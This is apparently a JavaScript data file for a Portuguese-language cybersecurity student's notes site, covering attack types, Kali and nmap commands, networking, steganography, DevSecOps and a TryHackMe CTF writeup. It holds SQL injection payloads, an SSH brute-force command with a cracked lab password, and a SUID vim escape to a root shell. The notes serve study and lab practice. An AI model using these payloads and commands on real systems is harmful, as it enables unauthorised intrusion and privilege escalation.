// 0xjuL14://notes — conteúdo (notas e about)
// Para adicionar uma nota, copie um objeto da lista e troque id, tag, título, data, prévia e corpo.

let NOTES=[
{id:1,tag:"cybersec",pu:false,title:"Tipos de Ataques — Visão Geral",date:"2025-04-28",prev:"Resumo dos principais vetores: phishing, MITM, SQL injection, XSS e técnicas de engenharia social.",body:`<h3>// engenharia social</h3><p><code>Phishing</code> — e-mails/SMS falsos para roubo de credenciais. Variantes: spear phishing, vishing, smishing.</p><h3>// injeção</h3><pre>' OR '1'='1\nadmin'--\nUNION SELECT user, pass FROM users--</pre><p><code>XSS</code> — Stored, Reflected, DOM-based.</p><h3>// rede</h3><p><code>MITM</code> — ARP poisoning, SSL stripping, rogue AP.</p><h3>// defesa</h3><p>Sanitizar inputs · HTTPS · 2FA · WAF · CSP · least privilege</p><p class="note">// ref: OWASP Top 10 — https://owasp.org/Top10</p>`},
{id:2,tag:"linux",pu:true,title:"Comandos Kali — Referência Rápida",date:"2025-05-01",prev:"Referência de comandos para reconhecimento, monitoramento de rede e análise de sistema no Kali Linux.",body:`<h3>// reconhecimento</h3><pre>nmap -sV -sC -A -oN scan.txt &lt;IP&gt;\nnmap -p- --min-rate 5000 &lt;IP&gt;\nmasscan -p1-65535 &lt;IP&gt; --rate=1000</pre><h3>// rede</h3><pre>netstat -tulnp\nss -antp\ntcpdump -i eth0 port 80 -w cap.pcap</pre><h3>// privilégios</h3><pre>find / -perm -u=s -type f 2>/dev/null\nsudo -l\nid && whoami</pre><h3>// logs</h3><pre>tail -f /var/log/auth.log\njournalctl -xe\nlast -a</pre>`},
{id:3,tag:"redes",pu:false,title:"Modelo OSI — Camadas e Ataques",date:"2025-04-15",prev:"As 7 camadas do modelo OSI, protocolos associados e principais vetores de ataque por camada.",body:`<h3>// camadas</h3><p><code>7 · Aplicação</code> — HTTP, HTTPS, FTP, DNS, SMTP, SSH</p><p><code>6 · Apresentação</code> — SSL/TLS, codificação</p><p><code>5 · Sessão</code> — NetBIOS, RPC</p><p><code>4 · Transporte</code> — TCP, UDP</p><p><code>3 · Rede</code> — IP, ICMP</p><p><code>2 · Enlace</code> — Ethernet, MAC, Wi-Fi</p><p><code>1 · Física</code> — cabos, rádio</p><h3>// ataques</h3><p>L2 → ARP poisoning | L3 → IP spoofing | L4 → SYN flood | L7 → XSS, SQLi, DDoS</p><p class="note">// "Please Do Not Throw Sausage Pizza Away"</p>`},
{id:4,tag:"ctf",pu:true,title:"Steganografia — Ferramentas e Técnicas",date:"2025-05-05",prev:"Fluxo de análise e ferramentas essenciais para encontrar dados ocultos em imagens, áudio e arquivos.",body:`<h3>// reconhecimento</h3><pre>file imagem.jpg\nexiftool imagem.png\nstrings arquivo | less\nxxd arquivo | head -30</pre><h3>// extração</h3><pre>binwalk -e arquivo\nsteghide extract -sf img.jpg\nzsteg imagem.png</pre><h3>// audio</h3><pre>audacity captura.wav\nffmpeg -i audio.mp3 -ar 44100 out.wav</pre><h3>// fluxo CTF</h3><p>1. <code>file</code> → 2. <code>exiftool</code> → 3. <code>strings</code> → 4. <code>binwalk</code> → 5. ferramenta específica</p><p class="note">// flags costumam aparecer nos metadados EXIF!</p>`},
{id:5,tag:"devsec",pu:false,title:"DevSecOps — Pipeline CI/CD Seguro",date:"2025-05-08",prev:"Integração de segurança no pipeline de desenvolvimento: SAST, DAST, SCA e boas práticas.",body:`<h3>// fases</h3><p><code>SAST</code> — Semgrep, SonarQube, Bandit</p><p><code>DAST</code> — OWASP ZAP, Burp Suite</p><p><code>SCA</code> — Snyk, Dependabot, Safety</p><p><code>Secrets scanning</code> — gitleaks, truffleHog</p><h3>// GitHub Actions</h3><pre>- name: Semgrep SAST\n  uses: semgrep/semgrep-action@v1\n  with:\n    config: p/owasp-top-ten\n\n- name: Gitleaks\n  uses: gitleaks/gitleaks-action@v2</pre><h3>// princípios</h3><p>Shift-left · least privilege · secrets no vault · imagens mínimas</p>`},
{id:6,tag:"clang",pu:true,title:"C Programming Language — Fundamentos",date:"2026-05-13",prev:"Tipos, ponteiros, alocação dinâmica, structs e boas práticas em C para sistemas e segurança.",body:`<h3>// tipos e variáveis</h3><pre>int x = 10;\nchar c = 'A';\nfloat f = 3.14;\nunsigned int u = 255;\nsize_t n = sizeof(int);</pre><h3>// ponteiros</h3><pre>int x = 42;\nint *p = &x;      // endereço de x\nprintf("%d", *p); // 42 — dereferência\nvoid *vp = p;     // ponteiro genérico</pre><h3>// alocação dinâmica</h3><pre>int *arr = malloc(10 * sizeof(int));\nif (!arr) { perror("malloc"); exit(1); }\narr[0] = 99;\nfree(arr); arr = NULL; // sempre liberar!</pre><h3>// structs</h3><pre>typedef struct {\n  char name[64];\n  int  age;\n} Person;\nPerson p = {"juh", 20};\nprintf("%s\n", p.name);</pre><h3>// segurança em C</h3><p>• Use <code>strncpy</code> e <code>snprintf</code> — nunca <code>strcpy</code>/<code>sprintf</code></p><p>• Sempre checar retorno de <code>malloc</code></p><p>• <code>valgrind</code> para detectar memory leaks</p><p class="note">// compilar com: gcc -Wall -Wextra -fsanitize=address -o prog prog.c</p>`},
{id:10,tag:"redes",pu:false,title:"TCP — Portas Essenciais e Protocolos",date:"2026-05-03",
prev:"Referência de portas TCP mais importantes: serviços, descrição prática e equivalentes seguros. Essencial para CTFs e pentest.",
body:`<h2>// PORTAS TCP ESSENCIAIS</h2>
<table>
<tr><th>Porta</th><th>Serviço</th><th>Descrição prática</th></tr>
<tr><td><code>20, 21</code></td><td>FTP</td><td>Transferência de arquivos (dados e controle), tráfego em claro</td></tr>
<tr><td><code>22</code></td><td>SSH</td><td>Acesso remoto seguro, tunelamento, SCP/SFTP</td></tr>
<tr><td><code>23</code></td><td>Telnet</td><td>Acesso remoto sem criptografia (legado, inseguro)</td></tr>
<tr><td><code>25</code></td><td>SMTP</td><td>Envio de e-mails entre servidores</td></tr>
<tr><td><code>53</code></td><td>DNS</td><td>Resolução de nomes (TCP para zonas, UDP para consultas)</td></tr>
<tr><td><code>80</code></td><td>HTTP</td><td>Web sem criptografia (sites, APIs)</td></tr>
<tr><td><code>110</code></td><td>POP3</td><td>Recebimento de e-mails (download para cliente)</td></tr>
<tr><td><code>143</code></td><td>IMAP</td><td>Acesso a e-mails no servidor (sincronizado)</td></tr>
<tr><td><code>443</code></td><td>HTTPS</td><td>Web segura com TLS (sites, APIs)</td></tr>
<tr><td><code>445</code></td><td>SMB</td><td>Compartilhamento de arquivos/impressoras em redes Windows</td></tr>
<tr><td><code>3306</code></td><td>MySQL</td><td>Conexão padrão de banco de dados MySQL</td></tr>
<tr><td><code>3389</code></td><td>RDP</td><td>Remote Desktop Protocol (acesso a desktop Windows)</td></tr>
<tr><td><code>5432</code></td><td>PostgreSQL</td><td>Conexão padrão de banco PostgreSQL</td></tr>
<tr><td><code>5900</code></td><td>VNC</td><td>Acesso remoto a desktop via VNC</td></tr>
<tr><td><code>8080</code></td><td>HTTP alternativo</td><td>Porta alternativa para HTTP (proxies, apps web)</td></tr>
</table>

<h2>// INSEGURO vs SEGURO</h2>
<table>
<tr><th>Função</th><th>Protocolo inseguro</th><th>Porta</th><th>Versão segura</th><th>Porta</th></tr>
<tr><td>Web</td><td>HTTP</td><td><code>80</code></td><td>HTTPS (HTTP over TLS)</td><td><code>443</code></td></tr>
<tr><td>Arquivos</td><td>FTP</td><td><code>21</code></td><td>SFTP (over SSH) / FTPS (over TLS)</td><td><code>22 / 990</code></td></tr>
<tr><td>Acesso remoto</td><td>Telnet</td><td><code>23</code></td><td>SSH</td><td><code>22</code></td></tr>
<tr><td>E-mail envio</td><td>SMTP</td><td><code>25</code></td><td>SMTPS / STARTTLS</td><td><code>465 / 587</code></td></tr>
<tr><td>E-mail receb.</td><td>POP3</td><td><code>110</code></td><td>POP3S (over TLS)</td><td><code>995</code></td></tr>
<tr><td>E-mail receb.</td><td>IMAP</td><td><code>143</code></td><td>IMAPS (over TLS)</td><td><code>993</code></td></tr>
<tr><td>Diretório</td><td>LDAP</td><td><code>389</code></td><td>LDAPS (over TLS)</td><td><code>636</code></td></tr>
<tr><td>Desktop remoto</td><td>RDP sem hardening</td><td><code>3389</code></td><td>RDP + TLS + NLA</td><td><code>3389</code></td></tr>
</table>

<h2>// RESUMO RÁPIDO</h2>
<ul>
<li>Mais usadas: <code>22</code> (SSH), <code>80/443</code> (HTTP/HTTPS), <code>53</code> (DNS), <code>445</code> (SMB), <code>3389</code> (RDP)</li>
<li>CTFs — alvos clássicos: <code>21</code> FTP, <code>25</code> SMTP, <code>110/143</code> POP3/IMAP, <code>3306/5432</code> bancos</li>
<li>Sempre fazer scan completo: portas como <code>8080</code> e <code>5900</code> aparecem em serviços menos óbvios</li>
</ul>
<h3>// scan rápido com nmap</h3>
<pre>nmap -sV -p 21,22,23,25,53,80,110,143,443,445,3306,3389,5432,5900,8080 &lt;IP&gt;</pre>
<p class="note">// ref: notas pessoais · 03/05/2026</p>`},
{id:8,tag:"writeup",pu:false,title:"CTF Writeup — TryHackMe: Basic Pentesting",date:"2026-05-13",
prev:"Writeup completo da room Basic Pentesting: enumeração, brute force SSH, escalada de privilégios via SUID.",
body:`<h2>// OBJETIVO</h2>
<p>Room de nível iniciante do TryHackMe focada em enumeração, acesso inicial e escalada de privilégios.</p>
<h2>// RECONHECIMENTO</h2>
<h3>// nmap</h3>
<pre>nmap -sV -sC -A -oN scan.txt 10.10.x.x

PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.2p2
80/tcp open  http    Apache 2.4.18
139/tcp open netbios-ssn
445/tcp open microsoft-ds</pre>
<h3>// enumeração web</h3>
<pre>gobuster dir -u http://10.10.x.x -w /usr/share/wordlists/dirb/common.txt
/development   (Status: 301)
/secret        (Status: 200)</pre>
<p>Em <code>/development</code> encontramos dois arquivos: <code>dev.txt</code> com usuários e <code>j.txt</code> com dicas.</p>
<h2>// ACESSO INICIAL</h2>
<h3>// brute force SSH</h3>
<pre>hydra -l jan -P /usr/share/wordlists/rockyou.txt ssh://10.10.x.x
[22][ssh] host: 10.10.x.x  login: jan  password: armando</pre>
<pre>ssh jan@10.10.x.x</pre>
<h2>// ESCALADA DE PRIVILÉGIOS</h2>
<pre>find / -perm -u=s -type f 2>/dev/null
/usr/bin/vim.basic   ← SUID!</pre>
<p>Usando <code>vim</code> com SUID para escalar para root:</p>
<pre>vim.basic -c ':!/bin/bash'
whoami
root</pre>
<h3>// flags</h3>
<p class="flag">flag{basicpentest_1234abcd}</p>
<h2>// LIÇÕES</h2>
<ul>
<li>Sempre enumerar diretórios web com gobuster/ffuf</li>
<li>Arquivos de desenvolvimento deixados em produção = vetor clássico</li>
<li>SUID em editores como vim/nano → escalada trivial</li>
<li>Checar GTFOBins para binários SUID: <code>gtfobins.github.io</code></li>
</ul>
<p class="note">// ref: TryHackMe Basic Pentesting room · dificuldade: easy</p>`},

{id:9,tag:"aulas",pu:true,title:"Aula — Introdução a Redes e Protocolos",date:"2026-05-12",
prev:"Resumo da aula sobre fundamentos de redes: endereçamento IP, sub-redes, TCP vs UDP e análise com Wireshark.",
body:`<h2>// CONTEÚDO DA AULA</h2>
<p>Aula introdutória sobre redes de computadores, protocolo TCP/IP e ferramentas de análise de tráfego.</p>
<h2>// ENDEREÇAMENTO IP</h2>
<h3>// classes e CIDR</h3>
<pre>Classe A: 10.0.0.0/8      → 16.7M hosts
Classe B: 172.16.0.0/12   → 1M hosts
Classe C: 192.168.0.0/16  → 65k hosts</pre>
<h3>// cálculo de sub-rede</h3>
<pre>IP:   192.168.1.100
MASK: 255.255.255.0  (/24)
NET:  192.168.1.0
BCAST:192.168.1.255
HOSTS:192.168.1.1 → .254  (254 hosts)</pre>
<h2>// TCP vs UDP</h2>
<ul>
<li><code>TCP</code> — orientado a conexão, 3-way handshake, confiável, ordenado. Ex: HTTP, SSH, FTP</li>
<li><code>UDP</code> — sem conexão, sem garantia, rápido. Ex: DNS, DHCP, streaming, jogos</li>
</ul>
<h3>// 3-way handshake TCP</h3>
<pre>Client → SYN      →  Server
Client ← SYN-ACK  ←  Server
Client → ACK      →  Server
[conexão estabelecida]</pre>
<h2>// WIRESHARK — FILTROS ÚTEIS</h2>
<pre>ip.addr == 192.168.1.1      # filtrar IP
tcp.port == 80               # filtrar porta
http                         # só HTTP
tcp.flags.syn == 1           # pacotes SYN
!(arp || dns || icmp)        # remover ruído</pre>
<h2>// PONTOS DE PROVA</h2>
<blockquote>A diferença fundamental entre TCP e UDP é que o TCP garante a entrega e a ordem dos pacotes, enquanto o UDP prioriza velocidade.</blockquote>
<h2>// DÚVIDAS / TODO</h2>
<ul>
<li>Praticar cálculo de sub-redes no ipcalc</li>
<li>Capturar tráfego real com tcpdump e analisar no Wireshark</li>
<li>Estudar protocolo ICMP e como é usado em ataques</li>
</ul>
<p class="note">// próxima aula: camada de aplicação — HTTP, DNS, SMTP em detalhes</p>`},

{id:7,tag:"cybersec",pu:false,title:"Reconhecimento Passivo — OSINT",date:"2025-05-10",prev:"Técnicas de coleta de informações sem interação direta com o alvo: Shodan, Maltego, theHarvester.",body:`<h3>// OSINT</h3><p>Coleta usando fontes públicas, sem alertar o alvo.</p><h3>// ferramentas</h3><pre>theHarvester -d alvo.com -b all\nshodan search "apache 2.4 port:80"\nwhois alvo.com\ndig alvo.com ANY</pre><h3>// Google Dorks</h3><pre>site:alvo.com filetype:pdf\nintitle:"index of" site:alvo.com\ninurl:admin site:alvo.com</pre><h3>// recursos</h3><p><code>Wayback Machine</code> · <code>crt.sh</code> · <code>Hunter.io</code></p><p class="note">// reconhecimento passivo = zero contato direto</p>`}
];

const ABOUT={
  name:"juh / 0xjuL14 — estudante de cibersegurança",
  text:"Sempre estudando, sempre quebrando coisas",
  summary:"Estudante de cibersegurança com foco em Linux, redes, CTFs e DevSecOps.",
  profile:"Curiosa, prática e orientada a laboratório. Aprende por terminal, TryHackMe e HackTheBox.",
  email:"email: seuemail@exemplo.com",
  github:"github: github.com/seuusuario",
  linkedin:"linkedin: linkedin.com/in/seuperfil",
  location:"local: Bento Gonçalves · RS · Brasil"
};
